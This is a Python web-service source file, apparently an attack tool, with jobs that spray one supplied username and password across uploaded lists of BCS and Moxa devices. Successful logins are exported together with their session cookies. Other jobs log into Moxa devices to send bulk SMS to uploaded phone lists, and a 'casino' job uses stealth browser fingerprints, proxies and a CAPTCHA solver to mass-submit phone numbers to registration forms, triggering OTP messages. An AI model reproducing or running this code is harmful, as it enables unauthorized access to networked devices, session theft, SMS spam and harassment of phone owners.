def _encrypt_bcs_password(plain: str) -> str:
    cipher = AES.new(AES_KEY, AES.MODE_CBC, AES_IV)
    ct = cipher.encrypt(pad(plain.encode("utf-8"), AES.block_size))
    return base64.b64encode(ct).decode()

def _bcs_strict_ok(r):
    if r.status_code != 200:
        return False
    ctype = r.headers.get("Content-Type", "").lower()
    if "json" not in ctype and not r.text.lstrip().startswith("{"):
        return False
    try:
        body = r.json()
    except ValueError:
        return False
    if not isinstance(body, dict):
        return False
    st = body.get("status")
    if st not in (0, "0"):
        return False
    msg = (body.get("message") or body.get("msg") or "").lower()
    if any(w in msg for w in ("error", "fail", "denied", "invalid")):
        return False
    return True

def _bcs_session_valid(session, base, timeout=8):
    try:
        r = session.post(f"{base}/cgi",
                        data=json.dumps({"id":"1","execute":1,"core":"user","function":"checkSession","values":[]}),
                        timeout=(timeout, timeout), verify=False)
        if r.status_code == 200:
            try:
                j = r.json()
                if isinstance(j, dict) and (j.get("status") in (0, "0") or j.get("values")):
                    return True
            except ValueError:
                return True
    except Exception:
        pass
    return True  # fallback مطابق للأصل

def bcs_login_sync(host, port, username, password, http_first, timeout=8):
    target_str = f"{host}:{port}" if port else host
    res = {"target": target_str, "status": "failed", "reason": ""}
    
    session = requests.Session()
    retry = Retry(total=2, connect=2, read=1, backoff_factor=0.5,
                  status_forcelist=(502, 503, 504),
                  allowed_methods=frozenset(["POST", "GET"]))
    adapter = HTTPAdapter(max_retries=retry, pool_connections=4, pool_maxsize=4)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "X-Requested-With": "XMLHttpRequest",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Accept": "application/json, text/javascript, */*; q=0.01",
    })
    
    if port:
        https_url = f"https://{host}:{port}"
        http_url  = f"http://{host}:{port}"
    else:
        https_url = f"https://{host}"
        http_url  = f"http://{host}"
    urls = [http_url, https_url] if http_first else [https_url, http_url]
    
    payload = {
        "id": "1", "execute": 1, "core": "user", "function": "login",
        "values": [{"username": username, "password": _encrypt_bcs_password(password)}],
    }
    data = json.dumps(payload)
    last_err = "no-connection"
    
    for base in urls:
        try:
            session.headers["Origin"] = base
            session.headers["Referer"] = f"{base}/login.html"
            r = session.post(f"{base}/cgi", data=data,
                            timeout=(timeout, timeout), verify=False, allow_redirects=True)
        except requests.exceptions.ConnectTimeout: last_err = "connect-timeout"; continue
        except requests.exceptions.ReadTimeout:    last_err = "read-timeout";    continue
        except requests.exceptions.SSLError:       last_err = "ssl-error";       continue
        except requests.exceptions.ConnectionError: last_err = "conn-refused";   continue
        except Exception as e:                     last_err = type(e).__name__;   continue
        
        if _bcs_strict_ok(r):
            if _bcs_session_valid(session, base, timeout):
                res["status"] = "success"
                res["reason"] = "ok"
                return res
            else:
                last_err = "status0-but-session-invalid"
                continue
        else:
            last_err = "auth-fail"
            break
    
    res["reason"] = last_err
    return res

@app.post("/start-bcs")
async def start_bcs(
    file: UploadFile = File(...),
    user: str = Form(...),
    password: str = Form(...),
    threads: int = Form(15),
    timeout: int = Form(8),
    http_first: str = Form("false"),
):
    raw = await file.read()
    lines = [ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    targets = []
    for ln in lines:
        if ":" in ln:
            try:
                h, p = ln.rsplit(":", 1)
                targets.append((h.strip(), int(p)))
            except ValueError:
                targets.append((ln, None))
        else:
            targets.append((ln, None))
    if not targets:
        raise HTTPException(400, "الملف فارغ")
    
    http_first_bool = str(http_first).lower() in ("true", "1", "yes")
    job_id = str(uuid.uuid4())[:8]
    BCS_JOBS[job_id] = {
        "status": "running", "total": len(targets), "done": 0, "results": [],
        "success_count": 0, "created_at": datetime.utcnow().isoformat(), "user": user,
        "config": {"threads": threads, "timeout": timeout, "http_first": http_first_bool},
    }
    _save_bcs_jobs()
    asyncio.create_task(run_bcs_job(job_id, targets, user, password, threads, timeout, http_first_bool))
    return {"job_id": job_id, "total": len(targets)}

@app.get("/status-bcs/{job_id}")
async def status_bcs(job_id: str):
    if job_id not in BCS_JOBS: raise HTTPException(404)
    return BCS_JOBS[job_id]

@app.get("/bcs-jobs")
async def bcs_jobs_list():
    items = []
    for jid, j in BCS_JOBS.items():
        items.append({
            "job_id": jid, "status": j.get("status", ""),
            "total": j.get("total", 0), "done": j.get("done", 0),
            "success_count": j.get("success_count", 0),
            "created_at": j.get("created_at", ""), "user": j.get("user", ""),
        })
    items.sort(key=lambda x: x.get("created_at", ""), reverse=True)
    return {"jobs": items}

@app.get("/download-bcs/{job_id}")
async def download_bcs(job_id: str):
    job = BCS_JOBS.get(job_id)
    if not job: raise HTTPException(404, "job not found")
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["Target", "Status", "Reason", "Timestamp"])
    count = 0
    for r in job["results"]:
        if r.get("status") == "success":
            w.writerow([r.get("target",""), r.get("status",""), r.get("reason",""), datetime.utcnow().isoformat()])
            count += 1
    if count == 0: raise HTTPException(400, "لا توجد نتائج ناجحة")
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
                             headers={"Content-Disposition": f'attachment; filename="bcs_success_{job_id}.csv"'})

async def run_bcs_job(job_id, targets, user, password, threads, timeout, http_first):
    job = BCS_JOBS[job_id]
    sem = asyncio.Semaphore(max(1, min(threads, 50)))
    async def one(item):
        async with sem:
            host, port = item
            res = await asyncio.to_thread(bcs_login_sync, host, port, user, password, http_first, timeout)
            job["results"].append(res)
            job["done"] += 1
            if res.get("status") == "success":
                job["success_count"] = job.get("success_count", 0) + 1
            _save_bcs_jobs()
            return res
    try:
        await asyncio.gather(*[one(t) for t in targets])
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"
        job["error"] = str(e)[:200]
    _save_bcs_jobs()

# ================= MOXA (login + SMS + history) =================
@app.get("/moxa-jobs")
async def moxa_jobs_list():
    items = []
    for jid, j in MOXA_JOBS.items():
        items.append({"job_id": jid, "status": j.get("status",""), "total": j.get("total",0),
                      "done": j.get("done",0), "success_count": j.get("success_count",0),
                      "created_at": j.get("created_at",""), "user": j.get("user","")})
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

@app.get("/download-moxa/{job_id}")
async def download_moxa(job_id: str):
    job = MOXA_JOBS.get(job_id)
    if not job: raise HTTPException(404)
    buf = io.StringIO(); w = csv.writer(buf); w.writerow(["Target", "Status", "Cookies"])
    count = 0
    for r in job["results"]:
        if r.get("status") == "success":
            w.writerow([r.get("target",""), r.get("status",""), r.get("cookies","")]); count += 1
    if count == 0: raise HTTPException(400, "لا توجد نتائج ناجحة")
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
                             headers={"Content-Disposition": f'attachment; filename="moxa_success_{job_id}.csv"'})

@app.post("/start-moxa")
async def start_moxa(file: UploadFile = File(...), user: str = Form(...), password: str = Form(...)):
    raw = await file.read()
    targets = [ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not targets: raise HTTPException(400, "الملف فارغ")
    job_id = str(uuid.uuid4())[:8]
    MOXA_JOBS[job_id] = {"status":"running","total":len(targets),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat(),"user":user}
    _save_moxa_jobs()
    asyncio.create_task(run_moxa_job(job_id, targets, user, password))
    return {"job_id": job_id, "total": len(targets)}

@app.get("/status-moxa/{job_id}")
async def status_moxa(job_id: str):
    if job_id not in MOXA_JOBS: raise HTTPException(404)
    return MOXA_JOBS[job_id]

async def run_moxa_job(job_id, targets, user, password):
    job = MOXA_JOBS[job_id]
    try:
        for target in targets:
            res = await moxa_login_async(target, user, password)
            job["results"].append(res); job["done"] += 1
            job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
            _save_moxa_jobs()
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    else:
        job["status"] = "completed"
    _save_moxa_jobs()

async def moxa_login_async(target_str, user, pw, timeout=15000):
    res = {"target": target_str, "status": "failed", "reason": ""}
    scheme = "http"; host = target_str
    if target_str.startswith("https://"): scheme = "https"; host = target_str.replace("https://","").split("/")[0]
    elif target_str.startswith("http://"): host = target_str.replace("http://","").split("/")[0]
    base = f"{scheme}://{host}"
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            ctx = await browser.new_context(ignore_https_errors=True)
            page = await ctx.new_page()
            await page.goto(f"{base}/Login.asp", wait_until="networkidle", timeout=timeout)
            await page.fill('input[name="Username"]', user)
            await page.fill('input[name="Password"]', pw)
            await page.click('input[name="Submit"]')
            await page.wait_for_load_state("networkidle", timeout=timeout)
            await page.goto(f"{base}/home.asp", wait_until="networkidle", timeout=timeout)
            content = await page.content()
            if "toplogo" in content and "InputPassword" not in content:
                res["status"]="success"; res["reason"]="Login Successful"
                res["cookies"]=json.dumps(await ctx.cookies())
            else:
                res["reason"]="Wrong credentials or blocked"
            await browser.close()
    except Exception as e: res["reason"] = str(e)[:100]
    return res

@app.post("/start-moxa-sms")
async def start_moxa_sms(
    targets: UploadFile = File(...), phones: UploadFile = File(...),
    msg_file: UploadFile = File(None), msg_text: str = Form(""),
    user: str = Form(...), password: str = Form(...), delay: int = Form(10),
):
    t_list = [ln.strip() for ln in (await targets.read()).decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    p_list = [ln.strip() for ln in (await phones.read()).decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    messages = []
    if msg_file and msg_file.filename:
        messages = [ln.strip() for ln in (await msg_file.read()).decode("utf-8", errors="ignore").splitlines() if ln.strip()]
    if not messages and msg_text.strip(): messages = [msg_text.strip()]
    if not t_list or not p_list or not messages: raise HTTPException(400, "بيانات ناقصة")
    tasks = []
    for t in t_list:
        for p in p_list:
            tasks.append((t, p, messages[len(tasks) % len(messages)]))
    job_id = str(uuid.uuid4())[:8]
    MOXA_SMS_JOBS[job_id] = {"status":"running","total":len(tasks),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat(),"user":user}
    _save_sms_jobs()
    asyncio.create_task(run_moxa_sms_job(job_id, tasks, user, password, delay))
    return {"job_id": job_id, "total": len(tasks)}

@app.get("/status-moxa-sms/{job_id}")
async def status_moxa_sms(job_id: str):
    if job_id not in MOXA_SMS_JOBS: raise HTTPException(404)
    return MOXA_SMS_JOBS[job_id]

async def run_moxa_sms_job(job_id, tasks, user, password, delay):
    job = MOXA_SMS_JOBS[job_id]
    try:
        for target, phone, msg in tasks:
            res = await moxa_send_sms_async(target, user, password, phone, msg)
            job["results"].append(res); job["done"] += 1
            job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
            _save_sms_jobs()
            await asyncio.sleep(delay)
    except Exception as e:
        job["status"]="error"; job["error"]=str(e)[:200]
    else:
        job["status"]="completed"
    _save_sms_jobs()

async def moxa_send_sms_async(target_str, user, pw, phone, msg, timeout=20000):
    res = {"target": target_str, "phone": phone, "status": "failed", "reason": ""}
    scheme = "http"; host = target_str
    if target_str.startswith("https://"): scheme = "https"; host = target_str.replace("https://","").split("/")[0]
    elif target_str.startswith("http://"): host = target_str.replace("http://","").split("/")[0]
    base = f"{scheme}://{host}"
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            ctx = await browser.new_context(ignore_https_errors=True)
            page = await ctx.new_page()
            await page.goto(f"{base}/Login.asp", wait_until="domcontentloaded", timeout=timeout)
            await page.fill('input[name="Username"]', user)
            await page.fill('input[name="Password"]', pw)
            await page.click('input[name="Submit"]')
            await page.wait_for_load_state("networkidle", timeout=timeout)
            await page.goto(f"{base}/manualSMS.asp", wait_until="domcontentloaded", timeout=timeout)
            await page.wait_for_timeout(1000)
            if "Login.asp" in page.url or "InputPassword" in await page.content():
                res["reason"]="Session failed"; await browser.close(); return res
            filled=False
            for sel in ['input[name="PhoneNumber"]','input[name="PhoneNo"]','input[name="Phone"]','input[name*="phone" i]','input[type="text"]']:
                el = await page.query_selector(sel)
                if el and await el.is_visible():
                    await el.click(); await page.keyboard.type(phone, delay=100); filled=True; break
            if not filled: res["reason"]="Phone field not found"; await browser.close(); return res
            filled=False
            for sel in ['textarea[name="Message"]','textarea[name="Content"]','textarea[name="SMSContent"]','textarea','input[name="Message"]']:
                el = await page.query_selector(sel)
                if el and await el.is_visible():
                    await el.click(); await page.keyboard.type(msg, delay=50); filled=True; break
            if not filled: res["reason"]="Message field not found"; await browser.close(); return res
            clicked=False
            for sel in ['input[name="Submit"]','input[type="submit"]','button:has-text("Send")','input[value*="Send" i]']:
                el = await page.query_selector(sel)
                if el and await el.is_visible(): await el.click(); clicked=True; break
            if not clicked: res["reason"]="Send button not found"; await browser.close(); return res
            await page.wait_for_load_state("networkidle", timeout=timeout)
            await page.wait_for_timeout(2000)
            new_content = await page.content()
            if "success" in new_content.lower() or "sent" in new_content.lower() or "manualSMS.asp" in page.url:
                res["status"]="success"; res["reason"]="SMS Sent"
            else:
                res["reason"]="Unknown response"
            await browser.close()
    except Exception as e: res["reason"] = str(e)[:100]
    return res

# ================= CASINO + INSPECT =================
def _parse_proxy(proxy_str):
    if not proxy_str: return None
    proxy_str = proxy_str.strip()
    if "://" not in proxy_str: proxy_str = "http://" + proxy_str
    p = urlparse(proxy_str)
    server = f"{p.scheme}://{p.hostname}:{p.port}" if p.port else f"{p.scheme}://{p.hostname}"
    d = {"server": server}
    if p.username and p.password: d["username"], d["password"] = p.username, p.password
    return d

@app.get("/inspect", response_class=HTMLResponse)
async def inspect(url: str = "", proxy: str = ""):
    url = url.strip()
    if not url.startswith(("http://","https://")): url = "https://" + url if not url.startswith("//") else "https:" + url
    try:
        async with async_playwright() as p:
            launch_args = {"headless": True, "args": ["--disable-blink-features=AutomationControlled","--no-sandbox","--disable-dev-shm-usage","--disable-gpu"]}
            ps = _parse_proxy(proxy)
            if ps: launch_args["proxy"] = ps
            browser = await p.chromium.launch(**launch_args)
            try:
                fp = get_fingerprint()
                ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"])
                await ctx.add_init_script(STEALTH_JS)
                page = await ctx.new_page()
                await page.goto(url, wait_until="domcontentloaded", timeout=45000)
                await page.wait_for_timeout(3000)
                info = await page.evaluate("""() => {
                    const v = el => !!(el.offsetWidth || el.offsetHeight);
                    return {title: document.title, url: location.href, inputs: [...document.querySelectorAll('input, button, select, textarea')].filter(v).map(el => ({tag: el.tagName.toLowerCase(), type: el.type||'', name: el.name||'', id: el.id||'', placeholder: el.placeholder||'', text: (el.innerText||'').trim().slice(0,80), aria: el.getAttribute('aria-label')||''}))};
                }""")
                shot = await page.screenshot()
                info["screenshot_b64"] = base64.b64encode(shot).decode()
                rows = "".join(f"<tr><td>{i+1}</td><td>{f['tag']}</td><td>{f['type']}</td><td>{f['name']}</td><td>{f['id']}</td><td>{f['placeholder']}</td><td>{f['text']}</td><td>{f['aria']}</td></tr>" for i, f in enumerate(info["inputs"]))
                return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Inspect</title><style>body{{font-family:system-ui;background:#0f172a;color:#e2e8f0;padding:24px;max-width:1100px;margin:auto}}h1,h2{{color:#38bdf8}}table{{width:100%;border-collapse:collapse;font-size:12px;margin:12px 0}}th,td{{padding:6px;border-bottom:1px solid #334155;text-align:right}}th{{color:#38bdf8}}code{{background:#1e293b;padding:2px 6px;border-radius:4px}}</style></head><body><h1>🕵️ نتيجة الفحص</h1><p><b>URL:</b> <code>{info['url']}</code></p><p><b>Title:</b> <code>{info['title']}</code></p><img src="data:image/png;base64,{info['screenshot_b64']}" style="max-width:100%;border-radius:8px"><h2>🔍 الحقول والأزرار ({len(info['inputs'])})</h2><table><thead><tr><th>#</th><th>tag</th><th>type</th><th>name</th><th>id</th><th>placeholder</th><th>text</th><th>aria</th></tr></thead><tbody>{rows}</tbody></table><p><a href="/">← رجوع</a></p></body></html>"""
            finally:
                await browser.close()
    except Exception as e:
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Error</title><style>body{{font-family:system-ui;background:#0f172a;color:#f87171;padding:40px;max-width:800px;margin:auto}}pre{{background:#1e293b;padding:20px;border-radius:10px;border:1px solid #ef4444;color:#e2e8f0;white-space:pre-wrap}}a{{color:#38bdf8}}</style></head><body><h1>❌ فشل الاتصال</h1><pre dir="ltr" style="text-align:left">{str(e)[:1000]}</pre><p><a href="/">← العودة</a></p></body></html>"""

@app.post("/start")
async def start(file: UploadFile = File(...), country_code: str = Form(...), cycles: int = Form(...), delay: int = Form(...), base_url: str = Form(...), proxy_url: str = Form(None)):
    raw = await file.read()
    phones = list(dict.fromkeys([ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]))
    if not phones: raise HTTPException(400, "الملف فارغ")
    job_id = str(uuid.uuid4())[:8]
    JOBS[job_id] = {"status":"queued","total":len(phones)*cycles,"done":0,"results":[]}
    asyncio.create_task(run_job(job_id, phones, country_code, cycles, delay, base_url, proxy_url))
    return {"job_id": job_id, "total": len(phones)*cycles}

@app.get("/status/{job_id}")
async def status(job_id: str):
    if job_id not in JOBS: raise HTTPException(404)
    return JOBS[job_id]

async def run_job(job_id, phones, country_code, cycles, delay, base_url, proxy_url):
    job = JOBS[job_id]; job["status"] = "running"
    solver = CaptchaSolver(TWOCAPTCHA_API_KEY)
    reg_url = f"{base_url.rstrip('/')}/en/registration?type=fast&bonus=CASINO&currency=ILS"
    try:
        async with async_playwright() as p:
            args = {"headless": True, "args": ["--no-sandbox","--disable-dev-shm-usage"]}
            ps = _parse_proxy(proxy_url)
            if ps: args["proxy"] = ps
            browser = await p.chromium.launch(**args)
            try:
                for cycle in range(1, cycles+1):
                    for phone in phones:
                        if job["status"] == "stopped": return
                        res = await run_one(browser, solver, phone, country_code, reg_url, cycle, job_id)
                        job["results"].append(res); job["done"] += 1
                        await asyncio.sleep(delay)
            finally: await browser.close()
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"
        job["results"].append({"phone": "ERROR", "status": "failed", "reason": str(e)[:150]})

async def run_one(browser, solver, phone, country_code, reg_url, cycle, job_id):
    fp = get_fingerprint()
    ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"])
    res = {"phone": phone, "cycle": cycle, "status": "failed", "reason": ""}
    try:
        await ctx.add_init_script(STEALTH_JS)
        page = await ctx.new_page()
        await page.goto(reg_url, wait_until="domcontentloaded", timeout=45000)
        await page.wait_for_timeout(2500)
        for sel in ['input[type="tel"]','input[name*="phone" i]']:
            el = await page.query_selector(sel)
            if el: await el.fill(f"{country_code}{phone}"); break
        try:
            await page.wait_for_selector('input[name*="code" i], input[type="number"]', timeout=15000)
            res["status"] = "otp_pending"
        except: res["reason"] = "no OTP field"
    except Exception as e: res["reason"] = str(e)[:100]
    finally: await ctx.close()
    return res

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.getenv("PORT", "8000")))
